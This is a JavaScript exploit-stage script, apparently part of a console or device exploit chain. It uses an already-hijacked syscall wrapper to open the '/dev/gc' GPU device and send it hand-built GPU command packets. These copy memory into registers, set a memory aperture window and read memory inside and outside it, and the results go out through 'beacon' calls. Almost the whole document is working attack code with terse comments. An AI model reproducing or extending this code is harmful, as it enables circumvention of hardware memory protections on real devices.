// probe453 — full aperture via memory->register, then TC read inside/outside.
// probe452: GPU mem 0xf800144000 -> register 0x2985 via COPY_DATA src_sel=2
// works and is repeatable. Program:
//   0x2985=0x1C00, 0x2986=0x1C02 (window [0x70000000,0x70080000)),
//   0x2841=3 (invalidate), read 0x2986, TC/L2 read 0x70000000 and 0x6ff00000.
// Sentinel: 0x226e is set to 0x5A5A by a memory->register copy before the first
// register->register read; a failed copy leaves 0x5A5A, a working one overwrites.
// Rounds: 0 open | 1-2 sentinel | 3-8 program | 9-10 high | 11-14 tc | 15 summary
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const MEM_LO = 0x00144000, MEM_HI = 0x000000f8; // 0xf800144000
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let high = 0, tcIn = 0, tcOut = 0;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function writeframe(value) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0001000); write32(F + 0x3c, 0);
  write32(F + 0x04, 0xc0033700);
  write32(F + 0x08, 0x00000200);
  write32(F + 0x0c, MEM_LO); write32(F + 0x10, MEM_HI); write32(F + 0x14, value);
  write32(F + 0x18, 0xc0001000); write32(F + 0x1c, 0);
}
function copyMemReg(lo, hi, dst) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100002); // src_sel=2 TC/L2, dst_sel=0 register, WR_CONFIRM
  write32(F + 0x10, lo); write32(F + 0x14, hi);
  write32(F + 0x18, dst); write32(F + 0x1c, 0);
}
function copyRegReg(src, dst) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, src); write32(F + 0x14, 0);
  write32(F + 0x18, dst); write32(F + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 16;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { writeframe(0x5A5A); return [FR('s1'), RD('sf1'), CL('sc1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) { copyMemReg(MEM_LO, MEM_HI, 0x226e); return [FR('s2'), RD('sf2'), CL('sc2'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 3) { writeframe(0x1C00); return [FR('l1'), RD('lf1'), CL('lc1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) { copyMemReg(MEM_LO, MEM_HI, 0x2985); return [FR('l2'), RD('lf2'), CL('lc2'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 5) { writeframe(0x1C02); return [FR('h1'), RD('hf1'), CL('hc1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 6) { copyMemReg(MEM_LO, MEM_HI, 0x2986); return [FR('h2'), RD('hf2'), CL('hc2'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 7) { writeframe(3); return [FR('i1'), RD('if1'), CL('ic1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 8) { copyMemReg(MEM_LO, MEM_HI, 0x2841); return [FR('i2'), RD('if2'), CL('ic2'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 9) { copyRegReg(0x2986, 0x226e); return [FR('r1'), RD('rf1'), CL('rc1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 10) return [RD('r2'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 11) { copyMemReg(0x70000000, 0, 0x226e); return [FR('t1'), RD('tf1'), CL('tc1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 12) return [RD('t2'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 13) { copyMemReg(0x6ff00000, 0, 0x226e); return [FR('u1'), RD('uf1'), CL('uc1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 14) return [RD('u2'), { address: t.errno_fn, args: [], tag: 'errno' }];
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const val = () => Number((u64(ro) >> 8n) & 0xffffffffn);
  if (R === 0) { fd = n(v[1]); return false; }
  if (R === 10) { high = val(); beacon('P453H', `0x2986=0x${high.toString(16)}`); return false; }
  if (R === 12) { tcIn = val(); beacon('P453I', `in=0x${tcIn.toString(16)}`); return false; }
  if (R === 14) { tcOut = val(); beacon('P453O', `out=0x${tcOut.toString(16)}|same=${tcIn === tcOut ? 1 : 0}`); return false; }
  if (R === 15) { beacon('P453', `high=0x${high.toString(16)}|in=0x${tcIn.toString(16)}|out=0x${tcOut.toString(16)}|aperture=${high === 0x1C02 ? 1 : 0}`); return false; }
  return false;
}
function poc_finish() {}
